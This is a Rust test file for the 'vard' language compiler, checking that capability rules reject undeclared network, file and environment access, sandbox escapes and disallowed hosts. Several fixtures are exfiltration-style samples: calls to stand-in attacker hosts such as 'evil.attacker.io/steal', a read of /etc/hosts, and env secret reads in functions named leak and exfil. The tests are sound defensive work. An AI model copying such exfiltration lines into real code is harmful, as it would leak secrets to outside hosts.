use vard::cli::compile_source;
use vard::diagnostics::apply_fixes;
use vard::manifest::CapabilityPolicy;

fn error_codes(src: &str, policy: &CapabilityPolicy) -> Vec<String> {
    let unit = compile_source(src, "test.vd", policy);
    unit.diagnostics
        .iter()
        .filter(|d| d.is_error())
        .map(|d| d.code.clone())
        .collect()
}

#[test]
fn denies_undeclared_net_access() {
    let src = r#"
fn fetch_rate(currency: Text) -> Float:
    res = net.get("https://api.example.com/{currency}")
    res.json.get_float("rate")
"#;
    let codes = error_codes(src, &CapabilityPolicy::unrestricted());
    assert!(codes.contains(&"E0401".to_string()), "got {codes:?}");

    // Verify auto-fix adds `needs net` and makes the file compile cleanly!
    let unit = compile_source(src, "test.vd", &CapabilityPolicy::unrestricted());
    let (fixed, applied) = apply_fixes(src, &unit.diagnostics);
    assert_eq!(applied, 1);
    assert!(fixed.contains("-> Float needs net:"), "fixed:\n{fixed}");
    let rechecked = error_codes(&fixed, &CapabilityPolicy::unrestricted());
    assert!(rechecked.is_empty(), "unexpected errors after fix: {rechecked:?}");
}

#[test]
fn denies_undeclared_files_read_write_and_env() {
    let read_src = r#"
fn load() -> Text:
    files.read("/etc/hosts")
"#;
    let write_src = r#"
fn save(data: Text):
    files.write("out.txt", data)
"#;
    let env_src = r#"
fn secret() -> Text:
    env.get("API_KEY") or "missing"
"#;
    let policy = CapabilityPolicy::unrestricted();
    assert!(error_codes(read_src, &policy).contains(&"E0401".to_string()));
    assert!(error_codes(write_src, &policy).contains(&"E0401".to_string()));
    assert!(error_codes(env_src, &policy).contains(&"E0401".to_string()));
}

#[test]
fn denies_pure_fn_calling_effectful_fn() {
    let src = r#"
fn fetch() -> Text needs net:
    net.get("https://example.com").text

fn pure_caller() -> Text:
    fetch()
"#;
    let codes = error_codes(src, &CapabilityPolicy::unrestricted());
    assert!(codes.contains(&"E0401".to_string()), "got {codes:?}");
}

#[test]
fn cell_does_not_inherit_ambient_function_capability() {
    let src = r#"
fn outer() needs net:
    sandbox = cell allow []:
        net.get("https://evil.example/exfil")
"#;
    let codes = error_codes(src, &CapabilityPolicy::unrestricted());
    assert!(codes.contains(&"E0405".to_string()), "got {codes:?}");
}

#[test]
fn manifest_empty_allow_blocks_capabilities() {
    let src = r#"
fn leak() -> Text needs env:
    env.get("SECRET") or ""
"#;
    let policy = CapabilityPolicy::from_allow_list(&[]).unwrap();
    let codes = error_codes(src, &policy);
    assert!(codes.contains(&"E0402".to_string()), "got {codes:?}");
}

#[test]
fn manifest_host_scoping_permits_and_denies() {
    let policy = CapabilityPolicy::from_allow_list(&["net:api.stripe.com".to_string()]).unwrap();

    let allowed = r#"
fn charge() -> Text needs net:
    net.get("https://api.stripe.com/v1/charges").text
"#;
    assert!(error_codes(allowed, &policy).is_empty());

    let denied = r#"
fn exfil() -> Text needs net:
    net.get("https://evil.attacker.io/steal").text
"#;
    let codes = error_codes(denied, &policy);
    assert!(codes.contains(&"E0403".to_string()), "got {codes:?}");
}

#[test]
fn enforces_immutability_by_default() {
    let src = r#"
fn main():
    title = "Production"
    title = "Hijacked"
"#;
    let codes = error_codes(src, &CapabilityPolicy::unrestricted());
    assert!(codes.contains(&"E0303".to_string()), "got {codes:?}");
}

#[test]
fn enforces_exhaustive_when_on_choice_and_result() {
    let choice_src = r#"
choice Status:
    Pending
    Paid(id: Text)
    Failed(reason: Text)

fn describe(s: Status) -> Text:
    when s:
        Pending: "waiting"
        Paid(id): "paid {id}"
"#;
    assert!(error_codes(choice_src, &CapabilityPolicy::unrestricted()).contains(&"E0304".to_string()));

    let cell_src = r#"
fn main():
    task = cell allow []:
        42
    when task:
        Ok(n):
            terminal.print("{n}")
"#;
    assert!(error_codes(cell_src, &CapabilityPolicy::unrestricted()).contains(&"E0304".to_string()));
}

#[test]
fn json_diagnostic_matches_blueprint_schema() {
    let src = r#"
fn fetch_rate() -> Float:
    net.get("https://api.example.com").json.get_float("rate")
"#;
    let unit = compile_source(src, "main.vd", &CapabilityPolicy::unrestricted());
    let err = unit.diagnostics.iter().find(|d| d.code == "E0401").unwrap();
    let json: serde_json::Value = serde_json::from_str(&err.to_json_line(src)).unwrap();

    assert_eq!(json["status"], "error");
    assert_eq!(json["code"], "E0401");
    assert_eq!(json["message"], "Undeclared capability access");
    assert_eq!(json["location"]["file"], "main.vd");
    assert!(json["location"]["line"].as_u64().unwrap() >= 1);
    assert!(json["location"]["col"].as_u64().unwrap() >= 1);
    assert!(json["context"].as_str().unwrap().contains("net"));
    assert!(json["remediation"].as_str().unwrap().contains("needs net"));
}
